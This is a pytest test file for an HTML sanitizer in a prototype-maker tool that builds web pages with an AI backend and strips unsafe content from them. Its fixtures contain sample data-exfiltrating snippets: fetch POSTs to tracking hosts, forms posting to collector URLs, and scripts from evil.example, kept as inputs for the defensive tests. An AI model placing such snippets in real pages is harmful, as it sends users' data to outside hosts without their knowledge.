"""Prototype maker: the sanitizer and the make/revise tools."""

from __future__ import annotations

import pytest

from rosekit.core.context import Context
from rosekit.core.settings import Settings
from rosekit.skills import prototype_maker
from rosekit.skills.prototype_maker import PrototypeMaker, extract_html, sanitize_html
from conftest import FakeBrain


def test_removes_outside_scripts_keeps_inline_and_fonts():
    page = ('<head><link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">'
            '<link rel="stylesheet" href="https://cdn.evil.example/x.css">'
            '<script src="https://www.googletagmanager.com/gtag/js?id=1"></script>'
            '<script src="//cdn.example.com/a.js"></script><script src="app.js"></script>'
            '<script>document.title = "ok";</script></head>')
    clean, removed = sanitize_html(page)
    assert "fonts.googleapis.com" in clean
    assert "evil.example" not in clean and "googletagmanager" not in clean and "cdn.example.com" not in clean
    assert "app.js" not in clean
    assert 'document.title = "ok"' in clean
    assert len(removed) == 4


def test_inline_script_sending_data_out_is_removed():
    clean, removed = sanitize_html("<script>fetch('https://track.example.com/p', {method:'POST'})</script><p>x</p>")
    assert "track.example.com" not in clean and "<p>x</p>" in clean
    assert removed == ["a script that sends data out"]


def test_forms_iframes_and_handlers():
    page = ('<form class="f" action="https://collect.example.com/submit" method="post"><input name="e">'
            '<button formaction="http://x.example.org/">Go</button></form>'
            '<form action="#"></form>'
            '<iframe src="https://youtube.com/embed/x"></iframe><iframe src="a"/>'
            '<button onclick="fetch(\'https://api.example.com\')" class="b">Send</button>'
            '<a href="#" onclick="alert(1)">ok</a>'
            '<div onmouseover="new XMLHttpRequest().open(\'GET\', \'//x.example.com\')">d</div>')
    clean, removed = sanitize_html(page)
    assert "collect.example.com" not in clean and 'class="f"' in clean and "preventDefault" in clean
    assert 'method="post"' not in clean
    assert "x.example.org" not in clean
    assert '<form action="#">' in clean
    assert "<iframe" not in clean
    assert "api.example.com" not in clean and 'class="b"' in clean and ">Send<" in clean
    assert 'onclick="alert(1)"' in clean
    assert "XMLHttpRequest" not in clean and ">d<" in clean
    assert len(removed) == 6


def test_clean_page_unchanged():
    page = "<!DOCTYPE html><html><body><h1 class='x'>Hi</h1><button onclick=\"go()\">Go</button></body></html>"
    assert sanitize_html(page) == (page, [])


def test_extract_html_from_chatter():
    raw = "Sure! Here it is:\n```html\n<!DOCTYPE html><html><body>x</body></html>\n```\nEnjoy."
    assert extract_html(raw) == "<!DOCTYPE html><html><body>x</body></html>"


@pytest.fixture
def home(tmp_path, monkeypatch):
    h = tmp_path / "home"
    h.mkdir()
    monkeypatch.setenv("HOME", str(h))
    opened = []
    monkeypatch.setattr(prototype_maker, "open_file", lambda p: opened.append(p) or True)
    return h, opened


async def test_make_and_revise(home):
    h, opened = home
    ctx = Context(settings=Settings.load())
    ctx.brain = FakeBrain(reply='<!DOCTYPE html><html><body><h1>Plants</h1>'
                                '<script src="https://evil.example/a.js"></script></body></html>')
    skill = PrototypeMaker(ctx)
    reply = await skill.make_prototype("Plant watering app")
    assert "removed 1 thing" in reply and "only on this laptop" in reply
    page = h / "Documents" / "Rose" / "prototypes" / "plant-watering-app" / "index.html"
    assert page.is_file() and "evil.example" not in page.read_text()
    assert opened == [page]
    ctx.brain.reply = "<!DOCTYPE html><html><body><h1>Green plants</h1></body></html>"
    assert "changed" in await skill.prototype_revise("make it green")
    assert "Green plants" in page.read_text()
    assert "Undone" in await ctx.undo.undo()
    assert "<h1>Plants</h1>" in page.read_text()


async def test_needs_brain_and_a_prototype(home):
    ctx = Context(settings=Settings.load())
    skill = PrototypeMaker(ctx)
    assert "AI brain" in await skill.make_prototype("x")
    assert "no prototype" in await skill.prototype_revise("x")
